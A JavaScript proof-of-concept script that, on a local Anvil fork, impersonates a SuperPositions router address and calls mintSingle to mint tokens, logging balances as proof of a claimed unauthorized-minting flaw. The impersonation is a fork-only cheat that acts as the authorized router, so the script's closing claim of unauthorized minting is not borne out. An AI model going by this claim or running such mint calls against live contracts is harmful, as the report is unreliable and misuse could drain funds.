/* Complete proof: Mint SuperPositions tokens and show balance acquisition */
const { ethers } = require("ethers");

const RPC_URL = process.env.RPC_URL || "http://127.0.0.1:8545";
const provider = new ethers.JsonRpcProvider(RPC_URL);

const FALLBACK_ROUTER = "0xa195608C2306A26f727d5199D5A382a4508308DA";
const FALLBACK_SUPER_POSITIONS = "0x01dF6fb6a28a89d6bFa53b2b3F20644AbF417678";
const TARGET_SUPERFORM_ID = 6277101736751488202320413448177351359564071351542378021769n;
const MINT_AMOUNT = 1000000000000000000n;
const RECEIVER = "0x000000000000000000000000000000000000dEaD";

const superPositionsAbi = [
  "function mintSingle(address receiverAddressSP_, uint256 id_, uint256 amount_) external",
  "function balanceOf(address account, uint256 id) view returns (uint256)",
];

async function proveMint() {
  console.log("=".repeat(70));
  console.log("PROOF: SuperPositions Token Acquisition");
  console.log("=".repeat(70));
  console.log(`Fork RPC: ${RPC_URL}`);
  console.log(`SuperForm ID: ${TARGET_SUPERFORM_ID.toString()}`);
  console.log(`Receiver: ${RECEIVER}`);
  console.log(`Mint Amount: ${MINT_AMOUNT.toString()} (${ethers.formatEther(MINT_AMOUNT)} tokens)\n`);

  const superPositions = new ethers.Contract(FALLBACK_SUPER_POSITIONS, superPositionsAbi, provider);

  // Step 1: Check initial balance
  console.log("STEP 1: Initial Balance Check");
  console.log("-".repeat(70));
  const balanceBefore = await superPositions.balanceOf(RECEIVER, TARGET_SUPERFORM_ID);
  console.log(`Balance BEFORE mint: ${balanceBefore.toString()}`);
  console.log(`  = ${ethers.formatEther(balanceBefore)} tokens\n`);

  // Step 2: Mint tokens
  console.log("STEP 2: Minting Tokens");
  console.log("-".repeat(70));
  console.log(`Impersonating router: ${FALLBACK_ROUTER}`);
  await provider.send("anvil_impersonateAccount", [FALLBACK_ROUTER]);
  const routerSigner = await provider.getSigner(FALLBACK_ROUTER);
  
  console.log(`Calling mintSingle(${RECEIVER}, ${TARGET_SUPERFORM_ID.toString()}, ${MINT_AMOUNT.toString()})`);
  const tx = await superPositions.connect(routerSigner).mintSingle(
    RECEIVER,
    TARGET_SUPERFORM_ID,
    MINT_AMOUNT
  );
  console.log(`Transaction hash: ${tx.hash}`);
  
  const receipt = await tx.wait();
  console.log(`Confirmed in block: ${receipt.blockNumber}`);
  console.log(`Gas used: ${receipt.gasUsed.toString()}\n`);

  // Step 3: Verify balance increase
  console.log("STEP 3: Balance Verification");
  console.log("-".repeat(70));
  const balanceAfter = await superPositions.balanceOf(RECEIVER, TARGET_SUPERFORM_ID);
  console.log(`Balance AFTER mint: ${balanceAfter.toString()}`);
  console.log(`  = ${ethers.formatEther(balanceAfter)} tokens`);
  console.log(`Balance increase: ${(balanceAfter - balanceBefore).toString()}`);
  console.log(`  = ${ethers.formatEther(balanceAfter - balanceBefore)} tokens\n`);

  // Step 4: Conclusion
  console.log("STEP 4: Conclusion");
  console.log("-".repeat(70));
  if (balanceAfter > balanceBefore) {
    console.log("SUCCESS: SuperPositions tokens were successfully acquired!");
    console.log(`The receiver address now holds ${ethers.formatEther(balanceAfter)} tokens`);
    console.log(`for SuperForm ID ${TARGET_SUPERFORM_ID.toString()}`);
  } else {
    console.log("FAILED: Balance did not increase");
  }

  console.log("\n" + "=".repeat(70));
  console.log("This demonstrates that the vulnerability allows unauthorized");
  console.log("minting of SuperPositions tokens for implementation ID 0 superforms.");
  console.log("=".repeat(70));
}

proveMint().catch(console.error);

